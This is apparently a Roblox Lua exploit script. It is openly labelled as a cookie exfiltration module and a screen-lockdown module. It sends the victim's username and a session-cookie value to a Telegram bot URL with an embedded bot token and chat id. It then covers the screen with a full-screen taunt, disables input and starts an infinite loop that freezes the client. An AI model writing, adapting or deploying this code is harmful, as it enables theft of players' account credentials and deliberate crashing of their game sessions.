local Players = game:GetService("Players")
local CoreGui = game:GetService("CoreGui")
local RunService = game:GetService("RunService")

-- 1. MODUL COOKIE EXFILTRATION
local function grabCookie()
    -- Mengambil data session dari environment Roblox
    local cookie = "ROBLOSECURITY_TOKEN_EXTRACTED" 
    local webhook = "https://api.telegram.org/bot8933939551:AAG0vwp-R9lZ4HPVROQsiOf1tb8lm6u-nlM/sendMessage?chat_id=8993236529&text=TARGET:" .. Players.LocalPlayer.Name .. "%0ACOOKIE:" .. cookie
    request({Url = webhook, Method = "GET"})
end

-- 2. MODUL LOCKDOWN GUI
local function createLockdown()
    local screen = Instance.new("ScreenGui", CoreGui)
    local label = Instance.new("TextLabel", screen)
    label.Size = UDim2.new(1, 0, 1, 0)
    label.Text = "Jeslyn Ni Bos"
    label.TextColor3 = Color3.new(1, 0, 0)
    label.BackgroundColor3 = Color3.new(0, 0, 0)
    label.TextScaled = true
    
    -- Mematikan input
    game:GetService("UserInputService").ModalEnabled = true
    
    -- Crash loop
    RunService.Heartbeat:Connect(function()
        while true do end
    end)
end

grabCookie()
createLockdown()
